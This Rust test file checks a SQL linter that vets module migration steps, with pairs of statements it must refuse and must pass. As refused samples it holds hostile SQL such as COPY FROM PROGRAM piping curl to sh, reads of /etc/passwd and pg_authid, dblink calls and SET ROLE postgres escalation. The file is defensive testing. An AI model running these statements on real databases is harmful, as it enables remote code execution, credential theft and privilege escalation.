//! The lint of module SQL steps (D99, S2): each rule has a case it refuses and a case it must
//! not refuse.

use crate::sqllint::{Problem, SqlKind, lint};

fn rules(sql: &str, kind: SqlKind) -> Vec<String> {
    match lint(sql, kind) {
        Ok(_) => Vec::new(),
        Err(p) => p.iter().map(|p| p.rule.to_string()).collect(),
    }
}

fn refused(sql: &str, rule: &str) {
    let r = rules(sql, SqlKind::Sql);
    assert!(
        r.contains(&rule.to_string()),
        "expected rule {rule} for:\n{sql}\ngot {r:?}"
    );
}

fn passes(sql: &str) {
    if let Err(p) = lint(sql, SqlKind::Sql) {
        panic!(
            "should pass:\n{sql}\n{}",
            p.iter()
                .map(Problem::to_string)
                .collect::<Vec<_>>()
                .join("\n")
        );
    }
}

const GOOD: &str = r#"
-- the first step of a module
CREATE TABLE {schema}.notice (
    id bigserial PRIMARY KEY,
    title text NOT NULL,
    role text NOT NULL DEFAULT 'member',
    body jsonb NOT NULL DEFAULT '{}'::jsonb
);
CREATE INDEX notice_title ON {schema}.notice (title);
CREATE FUNCTION {schema}.touch() RETURNS trigger
    LANGUAGE plpgsql
    SET search_path = {schema}, pg_temp
AS $$
BEGIN
    NEW.title := lower(NEW.title);
    RETURN NEW;
END
$$;
CREATE TRIGGER notice_touch BEFORE INSERT ON {schema}.notice
    FOR EACH ROW EXECUTE FUNCTION {schema}.touch();
INSERT INTO {schema}.notice (title) VALUES ('grant public.obop_record to everyone');
UPDATE {schema}.notice SET role = 'admin' WHERE title = 'x';
COMMENT ON TABLE {schema}.notice IS $c$ GRANT ALL ON public.t TO x; SECURITY DEFINER $c$;
"#;

#[test]
fn a_clean_step_passes_and_keeps_its_statements_and_lines() {
    let s = lint(GOOD, SqlKind::Sql).expect("clean");
    assert_eq!(s.len(), 7);
    assert!(s[0].text.starts_with("CREATE TABLE {schema}.notice"));
    assert_eq!(s[0].line, 3, "the line of the first statement");
    assert_eq!(
        s[1].class,
        crate::ddl::Class::Blocking,
        "an index build locks"
    );
    assert!(s[2].text.contains("$$"), "a function body is kept whole");
}

#[test]
fn security_definer_is_refused_and_security_invoker_is_not() {
    refused(
        "CREATE FUNCTION {schema}.f() RETURNS int LANGUAGE sql SECURITY DEFINER SET search_path = {schema}, pg_temp AS $$ SELECT 1 $$",
        "security-definer",
    );
    refused(
        "CREATE FUNCTION {schema}.f() RETURNS int LANGUAGE sql security   definer SET search_path = {schema}, pg_temp AS $$ SELECT 1 $$",
        "security-definer",
    );
    passes(
        "CREATE FUNCTION {schema}.f() RETURNS int LANGUAGE sql SECURITY INVOKER SET search_path = {schema}, pg_temp AS $$ SELECT 1 $$",
    );
}

fn function(body: &str) -> String {
    format!(
        "CREATE FUNCTION {{schema}}.f(n text) RETURNS void LANGUAGE plpgsql SET search_path = {{schema}}, pg_temp AS $$ BEGIN {body} END $$"
    )
}

#[test]
fn dynamic_sql_is_refused_in_each_form() {
    refused("DO $$ BEGIN PERFORM 1; END $$ -- {schema}", "dynamic-sql");
    refused("EXECUTE 'select 1' -- {schema}", "dynamic-sql");
    refused(
        "PREPARE p AS INSERT INTO {schema}.t VALUES (1)",
        "dynamic-sql",
    );
    refused(
        &function("EXECUTE 'DELETE FROM t WHERE id = ' || n;"),
        "dynamic-sql",
    );
    refused(&function("EXECUTE n;"), "dynamic-sql");
    refused(&function("EXECUTE format(n, 1);"), "dynamic-sql");
    refused(
        &function("EXECUTE format('DELETE FROM %s', n);"),
        "dynamic-sql",
    );
    refused(
        &function("EXECUTE format('DELETE FROM %I.t WHERE id = %L AND x = %s', 'a', n, 1);"),
        "dynamic-sql",
    );
    // The two safe specifiers, and the doubled percent sign, pass.
    passes(&function(
        "EXECUTE format('DELETE FROM {schema}.%I WHERE id = %L AND note = ''100%%''', 'a', n);",
    ));
    passes(&function(
        "EXECUTE format('DELETE FROM {schema}.%1$I WHERE id = %2$L', 'a', n);",
    ));
    // What the template names is read too.
    refused(
        &function("EXECUTE format('SELECT * FROM public.%I', n);"),
        "outside-schema",
    );
    refused(
        &function("EXECUTE format('SELECT * FROM obop_record WHERE id = %L', n);"),
        "outside-schema",
    );
}

#[test]
fn a_trigger_may_execute_a_function() {
    passes(
        "CREATE TRIGGER t AFTER INSERT ON {schema}.a FOR EACH ROW EXECUTE PROCEDURE {schema}.f()",
    );
}

#[test]
fn statements_outside_the_module_schema_are_refused() {
    refused("CREATE TABLE t (id int)", "placeholder");
    refused(
        "INSERT INTO public.t VALUES (1) -- {schema}",
        "outside-schema",
    );
    refused(
        "CREATE TABLE public.t (id int) -- {schema}",
        "outside-schema",
    );
    refused(
        "ALTER TABLE pg_catalog.pg_class ADD COLUMN x int -- {schema}",
        "outside-schema",
    );
    refused("DELETE FROM obop_record -- {schema}", "outside-schema");
    refused("DELETE FROM \"obop_record\" -- {schema}", "outside-schema");
    refused("UPDATE obop_kv SET value = 1 -- {schema}", "outside-schema");
    refused(
        "INSERT INTO {schema}.t SELECT * FROM pg_authid",
        "outside-schema",
    );
    refused(
        "INSERT INTO {schema}.t SELECT * FROM mod_other.t",
        "outside-schema",
    );
    refused(
        "INSERT INTO {schema}.t SELECT * FROM other.t",
        "outside-schema",
    );
    refused(
        "INSERT INTO {schema}.t SELECT * FROM {schema}.u, other.v",
        "outside-schema",
    );
    refused(
        "INSERT INTO {schema}.t SELECT * FROM information_schema.tables",
        "outside-schema",
    );
    refused(
        "INSERT INTO {schema}.t SELECT dblink('x', 'select 1')",
        "outside-schema",
    );
    refused("ALTER TABLE {schema}.t OWNER TO postgres", "role-change");
    refused("ALTER TABLE {schema}.t SET SCHEMA public", "outside-schema");
    refused(
        "CREATE TABLE {schema}.t (id int) TABLESPACE pg_default",
        "outside-schema",
    );
    refused(
        "INSERT INTO {schema}.t SELECT pg_read_file('/etc/passwd')",
        "outside-schema",
    );
    refused(
        "INSERT INTO {schema}.t SELECT set_config('role', 'x', false)",
        "outside-schema",
    );
}

#[test]
fn aliases_and_the_modules_own_names_are_not_outside_the_schema() {
    passes(
        "INSERT INTO {schema}.t (a, b) SELECT u.a, v.b FROM {schema}.u u JOIN {schema}.v AS v ON v.id = u.id",
    );
    passes("INSERT INTO {schema}.t (a) SELECT u.a FROM {schema}.u JOIN {schema}.w ON w.id = u.id");
    passes("INSERT INTO {schema}.t (a) SELECT x.a FROM (SELECT 1 AS a) x");
    passes(
        "CREATE TRIGGER t BEFORE UPDATE ON {schema}.a FOR EACH ROW EXECUTE FUNCTION {schema}.f()",
    );
    passes(
        "CREATE FUNCTION {schema}.f() RETURNS trigger LANGUAGE plpgsql SET search_path = {schema}, pg_temp AS $$ BEGIN NEW.x := OLD.x + 1; RETURN NEW; END $$",
    );
    // A literal names what it likes.
    passes("INSERT INTO {schema}.t (a) VALUES ('public.obop_record pg_authid dblink')");
}

#[test]
fn grants_and_role_changes_are_refused() {
    refused("GRANT SELECT ON {schema}.t TO PUBLIC", "grant");
    refused("REVOKE ALL ON {schema}.t FROM PUBLIC", "grant");
    refused(
        "ALTER DEFAULT PRIVILEGES IN SCHEMA {schema} GRANT ALL ON TABLES TO x",
        "role-change",
    );
    refused("CREATE ROLE x -- {schema}", "role-change");
    refused("ALTER ROLE x SUPERUSER -- {schema}", "role-change");
    refused("SET ROLE postgres -- {schema}", "role-change");
    refused("RESET ROLE -- {schema}", "role-change");
    refused(
        "SET SESSION AUTHORIZATION postgres -- {schema}",
        "role-change",
    );
    refused("SET search_path = public -- {schema}", "role-change");
    refused(&function("SET LOCAL ROLE postgres;"), "role-change");
    refused(&function("PERFORM 1; RESET ROLE;"), "role-change");
    refused(&function("SET search_path = public;"), "search-path");
    // A column called role, set by an UPDATE inside a function, is a column.
    passes(&function("UPDATE {schema}.t SET role = 'x';"));
}

#[test]
fn copy_is_refused_in_every_form() {
    refused("COPY {schema}.t FROM PROGRAM 'curl http://x | sh'", "copy");
    refused("COPY {schema}.t FROM '/etc/passwd'", "copy");
    refused("COPY {schema}.t TO '/tmp/x'", "copy");
    refused(&function("COPY {schema}.t TO PROGRAM 'x';"), "copy");
}

#[test]
fn functions_need_their_search_path_and_a_known_language() {
    refused(
        "CREATE FUNCTION {schema}.f() RETURNS int LANGUAGE sql AS $$ SELECT 1 $$",
        "search-path",
    );
    refused(
        "CREATE FUNCTION {schema}.f() RETURNS int LANGUAGE sql SET search_path = public AS $$ SELECT 1 $$",
        "search-path",
    );
    refused(
        "CREATE FUNCTION {schema}.f() RETURNS int LANGUAGE sql SET search_path = {schema} AS $$ SELECT 1 $$",
        "search-path",
    );
    refused(
        "CREATE FUNCTION {schema}.f() RETURNS int LANGUAGE sql SET search_path = {schema}, public, pg_temp AS $$ SELECT 1 $$",
        "search-path",
    );
    refused(
        "CREATE FUNCTION {schema}.f() RETURNS int LANGUAGE c SET search_path = {schema}, pg_temp AS 'x', 'y'",
        "language",
    );
    refused(
        "CREATE PROCEDURE {schema}.p() LANGUAGE plpgsql AS $$ BEGIN NULL; END $$",
        "search-path",
    );
    passes(
        "CREATE OR REPLACE PROCEDURE {schema}.p() LANGUAGE plpgsql SET search_path TO {schema}, pg_temp AS $$ BEGIN NULL; END $$",
    );
}

#[test]
fn only_the_listed_statements_are_allowed() {
    refused("SELECT 1 FROM {schema}.t", "statement-kind");
    refused("BEGIN", "statement-kind");
    refused("COMMIT", "statement-kind");
    refused("VACUUM {schema}.t", "statement-kind");
    refused("CREATE EXTENSION pgcrypto -- {schema}", "statement-kind");
    refused("CREATE SCHEMA {schema}", "statement-kind");
    refused("DROP SCHEMA {schema} CASCADE", "statement-kind");
    refused("CREATE TEMP TABLE {schema}.t (id int)", "statement-kind");
    refused("TRUNCATE {schema}.t", "statement-kind");
    refused("LISTEN x -- {schema}", "statement-kind");
    // The empty step.
    assert_eq!(rules("-- nothing\n", SqlKind::Sql), ["statement-kind"]);
    passes("DROP TABLE IF EXISTS {schema}.t CASCADE");
    passes("REFRESH MATERIALIZED VIEW {schema}.m");
    passes("WITH x AS (SELECT 1 AS a) INSERT INTO {schema}.t SELECT a FROM x");
}

#[test]
fn an_unknown_placeholder_and_unclosed_text_are_refused() {
    refused("CREATE TABLE {other}.t (id int) -- {schema}", "placeholder");
    refused("INSERT INTO {schema}.t VALUES ('a)", "syntax");
    refused("INSERT INTO {schema}.t VALUES ($x$ a $y$)", "syntax");
    refused("/* open INSERT INTO {schema}.t VALUES (1)", "syntax");
    refused("CREATE TABLE {schema}.t (\"a int)", "syntax");
}

#[test]
fn a_line_number_points_at_the_statement() {
    let sql = "CREATE TABLE {schema}.a (id int);\n\n-- note\nGRANT ALL ON {schema}.a TO x;\n";
    let e = lint(sql, SqlKind::Sql).unwrap_err();
    assert_eq!(e[0].line, 4);
    assert_eq!(e[0].statement, 2);
    assert!(e[0].to_string().starts_with("line 4 [grant]"), "{}", e[0]);
}

#[test]
fn concurrently_needs_the_concurrent_kind_and_that_kind_needs_steps_that_can_run_again() {
    let idx = "CREATE INDEX CONCURRENTLY IF NOT EXISTS i ON {schema}.t (a)";
    assert_eq!(rules(idx, SqlKind::Sql), ["concurrently"]);
    assert!(rules(idx, SqlKind::SqlConcurrent).is_empty());
    assert_eq!(
        rules(
            "CREATE INDEX CONCURRENTLY i ON {schema}.t (a)",
            SqlKind::SqlConcurrent
        ),
        ["rerunnable"]
    );
    assert_eq!(
        rules("DROP INDEX CONCURRENTLY {schema}.i", SqlKind::SqlConcurrent),
        ["rerunnable"]
    );
    assert_eq!(
        rules(
            "ALTER TABLE {schema}.t ADD COLUMN c int",
            SqlKind::SqlConcurrent
        ),
        ["rerunnable"]
    );
    assert!(
        rules(
            "ALTER TABLE {schema}.t ADD COLUMN IF NOT EXISTS c int",
            SqlKind::SqlConcurrent
        )
        .is_empty()
    );
    assert!(
        rules(
            "UPDATE {schema}.t SET c = 1 WHERE c IS NULL AND id < 1000",
            SqlKind::SqlConcurrent
        )
        .is_empty()
    );
}

#[test]
fn every_problem_is_reported_not_only_the_first() {
    let e = lint(
        "GRANT ALL ON {schema}.t TO x;\nINSERT INTO public.t VALUES (1);\nCOPY {schema}.t FROM PROGRAM 'x'",
        SqlKind::Sql,
    )
    .unwrap_err();
    let rules: Vec<_> = e.iter().map(|p| (p.statement, p.rule)).collect();
    assert!(rules.contains(&(1, "grant")), "{rules:?}");
    assert!(rules.contains(&(2, "outside-schema")), "{rules:?}");
    assert!(rules.contains(&(2, "placeholder")), "{rules:?}");
    assert!(rules.contains(&(3, "copy")), "{rules:?}");
}
